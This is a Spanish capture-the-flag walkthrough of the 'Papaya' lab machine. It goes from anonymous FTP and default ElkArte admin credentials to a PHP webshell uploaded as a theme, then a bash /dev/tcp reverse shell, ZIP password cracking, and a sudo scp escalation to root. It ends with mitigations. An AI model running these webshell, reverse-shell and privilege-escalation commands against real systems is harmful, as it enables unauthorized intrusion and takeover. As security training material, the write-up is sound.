### Información General

|Campo|Detalle|
|---|---|
|Plataforma|TheHackersLabs|
|Máquina|Papaya|
|IP|192.168.241.187|
|Dificultad|Media|
|Sistema Operativo|Linux (Debian)|
|Servicios|FTP (21), SSH (22), HTTP (80)|
|Vector inicial|FTP anónimo → vhost → RCE en ElkArte 1.1.9 (credenciales por defecto + subida de tema malicioso)|
|Escalada de privilegios|www-data → zip cifrado crackeado (John) → SSH `papaya` → `sudo NOPASSWD` sobre `scp` (GTFOBins) → root|

### Resumen del Ataque

El escaneo inicial reveló FTP, SSH y HTTP. El FTP permitía acceso anónimo y exponía `secret.txt`, cuyo contenido resultó ser un texto sin utilidad directa aparente en ese momento (aunque delataba un dominio en Nmap: `papaya.thl`). Añadiendo el vhost al `/etc/hosts` se accedió a un foro basado en **ElkArte 1.1.9**, versión vulnerable a un exploit público de Exploit-DB que requiere autenticación previa. Probando credenciales por defecto (`admin:password`) se obtuvo acceso al panel de administración, lo que permitió subir un "tema" en formato ZIP conteniendo una webshell PHP, logrando RCE como `www-data`. Enumerando el sistema se encontró un archivo `pass.zip` en `/opt`, protegido por contraseña; se crackeó offline con `zip2john` + John the Ripper (rockyou.txt), revelando dentro una contraseña adicional (`papayarica`) válida para el usuario del sistema `papaya` por SSH. Una vez autenticado, `sudo -l` mostró NOPASSWD sobre `/usr/bin/scp`, un binario catalogado en GTFOBins que permite invocar un programa `-S` (ssh alternativo) arbitrario, lo que se abusó para obtener una shell de root.

### Técnicas Usadas

- Escaneo de puertos con Nmap (`-p-`, `-sC -sV`)
- Acceso FTP anónimo y descubrimiento de vhost
- Explotación de ElkArte 1.1.9 mediante exploit público (Exploit-DB) tras login con credenciales por defecto
- Subida de webshell PHP disfrazada de tema (archivo ZIP) para RCE
- Obtención de reverse shell y estabilización de TTY
- Crackeo offline de ZIP protegido con contraseña (`zip2john` + John the Ripper)
- Abuso de `sudo NOPASSWD` sobre `scp` (GTFOBins) para escalar a root

### Desarrollo

**1. Escaneo de puertos completo**

```
sudo nmap -p- -sS --min-rate 5000 -n -vvv -Pn -oN ports 192.168.241.187
```

![](images/IMG-20260912182229410.png)

**2. Detección de versiones y scripts**

```
nmap -p 21,22,80 -sC -sV -oN allports 192.168.241.187 
```

![](images/IMG-20260912182229527.png)

![](images/IMG-20260912182229623.png)


Se detecta FTP anónimo habilitado y un redirect HTTP hacia el vhost `papaya.thl`.

**3. Acceso FTP anónimo**

```
ftp 192.168.241.187
```

![](images/IMG-20260912182229726.png)

**4. Listado y descarga de archivo**

```
ftp> ls
```

![](images/IMG-20260912182229822.png)

```
ftp> get secret.txt
```

```
cat secret.txt 
```

![](images/IMG-20260912182229926.png)

**5. Añadiendo el vhost y accediendo a la web**

Se añade `papaya.thl` al `/etc/hosts`.

```
http://papaya.thl/
```

![](images/IMG-20260912182230023.png)

Al pie de la página se identifica la versión del foro: **ElkArte 1.1.9**.

![](images/IMG-20260912182230124.png)


**6. Búsqueda del exploit**

```
https://www.exploit-db.com/exploits/52026
```

El exploit requiere autenticación previa en el panel. Se prueban credenciales por defecto y se accede con `admin:password`.

![](images/IMG-20260912182230214.png)

**7. Creación de webshell y subida como "tema"**

```
<?php system($_GET['cmd']); ?>
```

```
zip test.zip test.php
```

Se sube el archivo ZIP como "nuevo tema" desde el panel de administración.

![](images/IMG-20260912182230310.png)

**8. Ejecución de comandos vía webshell**

```
http://papaya.thl/themes/test/test.php?cmd=id
```

![](images/IMG-20260912182230414.png)

**9. Obtención de reverse shell**

```
http://papaya.thl/themes/test/test.php?cmd=bash -c 'bash -i %26>/dev/tcp/192.168.241.128/1234 <%261'
```

```
└─$ nc -lvnp 1234
```

![](images/IMG-20260912182230527.png)

**10. Estabilización de la TTY**

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

**11. Enumeración del sistema**

```
www-data@papaya:/home$ whoami
```

![](images/IMG-20260912182230687.png)

```
www-data@papaya:/home$ grep bash /etc/passwd
```

![](images/IMG-20260912182230778.png)

**12. Búsqueda de binarios SUID**

```
www-data@papaya:/home$ find / -perm -4000 -type f 2>/dev/null
```

![](images/IMG-20260912182230875.png)

El binario `7z` con SUID llama la atención para más adelante.

**13. Archivo ZIP protegido en /opt**

```
www-data@papaya:/home$ cd /opt
www-data@papaya:/opt$ ls
```

![](images/IMG-20260912182230958.png)

**14. Exfiltración y crackeo offline del ZIP**

```
www-data@papaya:/opt$ python3 -m http.server 8080
```

```
wget http://192.168.241.187:8080/pass.zip 
```

```
zip2john pass.zip > pass.txt
john --wordlist=/usr/share/wordlists/rockyou.txt pass.txt
```

![](images/IMG-20260912182231054.png)

**15. Extracción del ZIP con 7z SUID**

```
www-data@papaya:/opt$ LFILE=pass.zip  
www-data@papaya:/opt$ 7z e $LFILE -o/tmp
```

```
7-Zip [64] 16.02 : Copyright (c) 1999-2016 Igor Pavlov : 2016-05-21
p7zip Version 16.02 (locale=C,Utf16=off,HugeFiles=on,64 bits,1 CPU AMD Ryzen 7 5700U with Radeon Graphics          (860F81),ASM,AES-NI)

Scanning the drive for archives:
1 file, 173 bytes (1 KiB)

Extracting archive: pass.zip
--
Path = pass.zip
Type = zip
Physical Size = 173

    
Would you like to replace the existing file:
  Path:     /tmp/pass.txt
  Size:     0 bytes
  Modified: 2024-07-02 17:13:53
with the file from archive:
  Path:     pass.txt
  Size:     11 bytes (1 KiB)
  Modified: 2024-07-02 17:13:53
? (Y)es / (N)o / (A)lways / (S)kip all / A(u)to rename all / (Q)uit? Y

               
Enter password (will not be echoed):
Everything is Ok

Size:       11
Compressed: 173
```

```
www-data@papaya:/opt$ cd /tmp
www-data@papaya:/tmp$ cat pass.txt 
papayarica
```

![](images/IMG-20260912182231144.png)

**16. Acceso SSH como papaya**

```
ssh papaya@192.168.241.187
```

```
papaya@papaya:~$ whoami
```

![](images/IMG-20260912182231243.png)

**17. Flag de usuario**

```
papaya@papaya:~$ cat user.txt 
```

![](images/IMG-20260912182231324.png)

**18. Revisión de privilegios sudo**

```
papaya@papaya:~$ sudo -l
```

![](images/IMG-20260912182231426.png)

**19. Escalada a root abusando de scp (GTFOBins)**

```
papaya@papaya:~$ TF=$(mktemp)
papaya@papaya:~$ echo 'bash 0<&2 1>&2' > $TF
papaya@papaya:~$ chmod +x "$TF"
papaya@papaya:~$ sudo scp -S $TF x y:
```

```
root@papaya:/home/papaya# whoami
```

![](images/IMG-20260912182231505.png)

**20. Flag de root**

```
root@papaya:/home/papaya# cd /root
root@papaya:~# cat root.txt 
```

![](images/IMG-20260912182231606.png)

### Lecciones Aprendidas

- El acceso FTP anónimo, aunque sea de solo lectura, casi siempre filtra información útil (nombres de dominio, pistas, credenciales) que sirve como punto de partida.
- Las credenciales por defecto (`admin:password`) siguen siendo un vector de compromiso trivial en paneles de administración de aplicaciones expuestas.
- Un CMS/foro desactualizado como ElkArte 1.1.9 es explotable con exploits públicos si un atacante logra autenticarse, incluso con permisos limitados de administrador de temas.
- Archivos protegidos por contraseña (ZIP, KeePass, etc.) dejados en rutas accesibles por el usuario del servicio web son objetivo directo de ataques de diccionario offline.
- `scp` con `sudo NOPASSWD` es un binario listado en GTFOBins: su opción `-S` permite especificar un programa "ssh" arbitrario que se ejecuta con los privilegios de sudo, lo que da una shell de root directa.

### Medidas de Mitigación

- Deshabilitar el acceso FTP anónimo o restringirlo estrictamente a lo imprescindible, sin exponer archivos con pistas del sistema.
- Cambiar inmediatamente las credenciales por defecto de cualquier panel de administración tras la instalación.
- Mantener actualizado el software de terceros (ElkArte y sus plugins/temas) y restringir la capacidad de subir archivos ejecutables (ZIP con PHP) desde el panel de temas.
- No dejar archivos sensibles (aunque estén "protegidos" por contraseña) en rutas de sistema accesibles por el usuario del servicio web; usar contraseñas robustas si es inevitable.
- Nunca otorgar `sudo NOPASSWD` sobre `scp`, `rsync`, `tar` u otras utilidades de transferencia/backup sin revisar su listado en GTFOBins.
